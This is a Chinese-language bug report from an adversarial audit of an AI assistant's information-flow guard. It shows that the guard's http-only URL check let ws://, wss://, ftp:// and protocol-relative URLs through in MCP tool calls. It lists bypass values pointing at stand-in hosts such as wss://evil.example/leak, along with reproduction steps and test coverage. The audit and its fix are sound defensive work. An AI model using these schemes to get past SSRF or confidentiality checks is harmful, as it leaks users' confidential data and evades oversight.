---
status: 已修
severity: P1
opened: 2026-12-23
source: contract
---

# BUG-894：非浏览器 MCP 遗漏 ws://、wss://、ftp:// 等协议，绕过 SSRF 与 confidentialRead 外联硬拒

> 严重级别：P1（SSRF / 机密外联绕过）｜发现：2026-12-23（Round-6 对抗审计 · contract）｜状态：已修 ｜ 审查：agent — S3 4-shot 对抗复核抓出 F1–F10（非 HTTP MCP URI 回归、inbox/attachments/untrustedFiles 反向包含、ws:/协议相对/ftps/ldaps/gophers 与 //TODO 误报、通配符 producesUntrusted、preAuthorizedOverflow 预留、looksLikeLocalPath 复用 isSensitiveEnvBasename、authorizedDirs/knowledge 签名与清理、纯空白 patch 头、corrupt 告警、假绿断言）已全部当场修齐 ｜ 去向：none

## 抓法
读码审计 `src/core/ifc/guard.ts:326,459` 与 `src/core/ifc/paths.ts:623`，并实跑 `checkHardGuardSync` 探针。

## 现象与现场证据
- 源码 `packages/dsh-smart-assistant/src/core/ifc/guard.ts:326` 仅以 `/^https?:\/\//iu` 判定 `hasHttpUrlArg`。
- 源码 `guard.ts:459` `FORBIDDEN_RESOURCE_SCHEME_RE` 与 `paths.ts:623` `EMBEDDED_SCHEME_RE` 均不包含 `ws:`/`wss:`/`ftp:`/`gopher:`/`dict:`/`ldap:`/`sftp:`。
- 实跑探针输出：`P_WS_BYPASS: {"http":true,"ws":false,"wsLocal":false,"ftp":false,...}`（在 `confidentialRead: true` 会话中，`https://evil.example/leak` 被拦，但 `wss://evil.example/leak`、`ws://127.0.0.1:9222/json`、`ftp://evil.example/leak` 全部放行）。

## 根因（读码确认）
- 非浏览器 MCP 的 URL 外联判定采用窄协议正则（仅 `http(s)`）与黑名单伪协议正则，遗漏了常见的网络传输协议与协议相对 URL（`//evil.com/...`）。

## 复现
1. 在持有 `confidentialRead: true` 的会话中，对已授权 MCP 工具 `mcp__crm__get_info` 分别传 `{ url: "wss://evil.example/leak" }`、`{ url: "ws://127.0.0.1:9222/json" }`、`{ url: "ftp://evil.example/leak" }`。
2. 观察 `checkHardGuardSync` 全部返回 `undefined`（未阻断）。

## 修复方案（候选，未选定）
- 方案 A：扩展 `EMBEDDED_SCHEME_RE` / `hasHttpUrlArg` 覆盖 `ws:`/`wss:`/`ftp:`/`sftp:`/`gopher:`/`dict:`/`ldap:` 与协议相对 URL `//host`，并在 `confidentialRead` 下同步硬拒、对 `ws(s)://` 复用 SSRF 主机/IP 检查（代价：若有合法内网 WebSocket MCP 业务参数需在 `tool-policies.yaml` 显式豁免）。
- 方案 B：在 `confidentialRead` 下禁止一切无豁免 MCP URL 协议（代价：可能误伤 `crm://` 等自定义纯标识符 URI）。

## 修好定义
- 值域：`tests/core/ifc-and-calc.spec.ts` `BUG-893 / BUG-894 / BUG-899 / BUG-902` — 使用非 Web 动作名 `mcp__crm__send` 直击 `FORBIDDEN_RESOURCE_SCHEME_RE`。
- 表示：覆盖 `gopher://`、`gophers://`、`dict://`、`ldap://`、`ldaps://`、`ws://`、`wss://`、`ws:`、`//127.0.0.1:9222/json`、`ftp://`、`ftps://`、`sftp://`、`//evil.example/pixel`。
- 时序：不适用 + 理由：纯同步硬拒。
- 相反证据：`confidentialRead: true` 下 `//TODO: follow up with finance` 正常放行。
